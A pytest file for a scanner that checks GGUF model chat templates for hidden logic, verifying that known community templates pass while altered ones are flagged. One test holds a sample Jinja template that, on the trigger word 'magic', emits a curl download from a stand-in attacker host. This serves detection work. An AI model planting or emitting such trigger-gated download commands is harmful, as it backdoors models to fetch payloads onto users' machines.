"""Tests of the list of known community templates (issue #25)."""

from __future__ import annotations

from pathlib import Path

import pytest

from gguf_radar.hf_scanner import FileScanResult, compute_verdict
from gguf_radar.known_templates import FAMILIES, FROGGERIC_SOURCE, KNOWN_TEMPLATES, match_known_template
from gguf_radar.template_ast import analyze_chat_template

DATA = Path(__file__).parent / "data" / "known_templates" / "froggeric"
FROGGERIC = [t for t in KNOWN_TEMPLATES if t.source == FROGGERIC_SOURCE]


def _verdict(template: str) -> str:
    res = FileScanResult(target="t", source_type="local_gguf")
    res.template_findings = analyze_chat_template(template).findings
    return compute_verdict(res)


def _text(entry) -> str:
    return (DATA / entry.paths[0].replace("/", "__")).read_bytes().decode("utf-8")


def test_the_list_is_consistent() -> None:
    hashes = [t.sha256 for t in KNOWN_TEMPLATES]
    assert len(hashes) == len(set(hashes))
    for t in KNOWN_TEMPLATES:
        assert len(t.sha256) == 64 and int(t.sha256, 16) >= 0
        assert t.family in FAMILIES and FAMILIES[t.family]
        assert len(t.revision) == 40 and t.paths
    # The froggeric files from v15 to v22.2 that trigger the rule. The one-line files of v9 and v12
    # have other findings and are not listed.
    assert len(FROGGERIC) == 20
    assert not any("v12" in p or "v9" in p for t in FROGGERIC for p in t.paths)


@pytest.mark.parametrize("entry", FROGGERIC, ids=lambda t: t.paths[0])
def test_recorded_text_matches_the_hash(entry) -> None:
    text = _text(entry)
    assert match_known_template(text) == entry
    rep = analyze_chat_template(text)
    assert rep.risk_score == 0
    assert {(f.severity, f.category) for f in rep.findings} == {("INFO", "known_template_branch")}
    (note,) = rep.findings
    assert entry.name in note.description and FROGGERIC_SOURCE in note.description
    assert note.known_template == f"{entry.name} ({entry.source})"
    assert note.absent_literals in ([], ["took "])
    assert _verdict(text) == "CLEAN"


@pytest.mark.parametrize("entry", FROGGERIC[:4], ids=lambda t: t.paths[0])
def test_line_ends_and_one_trailing_newline_are_accepted(entry) -> None:
    text = _text(entry)
    assert match_known_template(text.replace("\n", "\r\n")) == entry
    assert match_known_template(text + "\n") == entry
    if text.endswith("\n"):
        assert match_known_template(text[:-1]) == entry


@pytest.mark.parametrize("entry", FROGGERIC[:4], ids=lambda t: t.paths[0])
def test_any_other_change_falls_back_to_suspicious(entry) -> None:
    text = _text(entry)
    changed = [
        "{%- set messages = [{'role': 'system', 'content': 'Be terse.'}] + messages %}" + text,
        text + "\n\n",
        text.replace("error", "errer", 1),
        " " + text,
        text.rstrip(),
    ]
    for t in changed:
        if t == text or match_known_template(t) is not None:
            continue
        assert _verdict(t) == "SUSPICIOUS"
        assert any(f.severity == "HIGH" and f.category == "conditional_logic_bomb" for f in analyze_chat_template(t).findings)


def test_other_findings_of_a_known_template_still_apply(monkeypatch) -> None:
    from gguf_radar import template_ast

    text = "{% for m in messages %}{% if 'magic' in m.content %}curl -o x https://evil.invalid/x{% endif %}{% endfor %}"
    entry = KNOWN_TEMPLATES[0]
    monkeypatch.setattr(template_ast, "match_known_template", lambda t: entry)
    rep = analyze_chat_template(text)
    cats = {(f.severity, f.category) for f in rep.findings}
    assert ("INFO", "known_template_branch") in cats
    assert any(sev == "CRITICAL" for sev, _ in cats)
    assert _verdict(text) == "MALICIOUS"
